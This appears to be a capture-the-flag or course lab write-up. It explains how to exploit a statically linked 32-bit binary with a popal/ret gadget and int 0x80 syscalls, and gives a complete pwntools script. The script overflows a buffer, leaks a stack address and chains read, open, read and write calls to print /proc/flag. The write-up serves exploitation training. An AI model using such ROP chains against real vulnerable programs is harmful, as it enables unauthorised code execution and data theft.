## Description
So this one is a bit more challenging. It’s a statically linked binary so we can’t ret into libc even if we leak an address. The binary itself is quite small so we don’t have many useful pop instructions to set up the registers at first glance.  

I noticed the `read` function in the binary has a mysterious `sub al, 0x61` instruction that seemed out of place. If we look at the opcode, we can see it’s `\x61\xc3`, AKA `popal; ret;` gadget. This allows us to set all the registers except ESP and EIP. This is also found by ropper: `0x08049013: popal; ret;`

Though we can use this popad_ret argument to set function arguments, we still need a pointer to store the `/proc/flag` string. There is a memory leak during the `write()` that leaks a few stack addresses, but I could not find a reliable stack address that would point to the start of my first payload. So instead, I created a “static” buffer in low stack memory by subtracting a large value from the leaked stack pointer. Since the program itself doesn’t really grow the stack this far, it is a reliable place to read/write. We can then use read to read /proc/flag, then open the flag file, and finally print it out. 

We can make syscalls by just using the popal combined with the `int 0x80; ret` gadgets found in some of the binary’s functions.  

1. leak a stack address, and calculate fixed stack address for a buffer `buf`
2. `read(0, buf, 11)` to read /proc/flag string into the buffer
3. `open(buf, 0, 0)` to open the flag, it will be in FD 3
4. `read(3, buf, 1050)`

## Exploit

```
#!/usr/bin/env python3

from pwn import * 
import os, sys

BIN = '/home/lab06/pop/target'
SCRIPT = """
init-pwndbg
b *0x8049060
c
"""
DEBUG = '-d' in sys.argv

elf = ELF(BIN)
funcs = []

syscall_ret = p32(0x804901d)
main = p32(0x8049047)
main_read = p32(0x8049054)
popal_ret = p32(0x8049013)
def launch(): 
    if DEBUG: 
        p = gdb.debug(ARGV, env=ENV, gdbscript=SCRIPT)
    else: 
        p = process(ARGV, env=ENV)

    return p 

ENV = {}
ARGV = [BIN]

payload = b'/proc/flag'
payload += cyclic(length=252-len(payload))
payload += b'BBBB'
payload += main

io = launch()
io.sendline(payload)
io.recvuntil(b'BBBB')
io.recv(4)
stack = u32(io.recv(4)) - 0x1000 
print(f'leaked stack address: ', hex(stack))
'''
*EAX  0xdeadbeef
*EBX  5
*ECX  7
*EDX  6
*EDI  1
*ESI  2
*EBP  3
'''
payload = b'A'*256
payload += popal_ret
payload += p32(1) # EDI
payload += p32(2) # ESI
payload += p32(3) # EBP
payload += p32(4) #
payload += p32(0) # EBX
payload += p32(11) # EDX
payload += p32(stack) # ECX
payload += p32(3) # EAX
payload += syscall_ret # read "/proc/flag" into leaked address

payload += popal_ret
payload += p32(1) # EDI
payload += p32(2) # ESI
payload += p32(3) # EBP
payload += p32(4) #
payload += p32(stack) # EBX
payload += p32(0) # EDX
payload += p32(0) # ECX
payload += p32(5) # EAX
payload += syscall_ret # open /proc/flag for reading

payload += popal_ret
payload += p32(1) # EDI
payload += p32(2) # ESI
payload += p32(3) # EBP
payload += p32(4) #
payload += p32(3) # EBX (fd = 3)
payload += p32(1050) # EDX
payload += p32(stack) # ECX
payload += p32(3) # EAX
payload += syscall_ret # read /proc/flag for reading

payload += popal_ret
payload += p32(1) # EDI
payload += p32(2) # ESI
payload += p32(3) # EBP
payload += p32(4) #
payload += p32(1) # EBX (fd = stdout)
payload += p32(1050) # EDX
payload += p32(stack) # ECX
payload += p32(4) # EAX
payload += syscall_ret # write /proc/flag contents to stdout



print(f"[*] Payload length: {hex(len(payload))} bytes:")
io.sendline(payload) # configure our buffer to a known memory location, and read again
input('[+] press ENTER to get flag:')
io.sendline(b'/proc/flag\x00')
io.interactive()
```
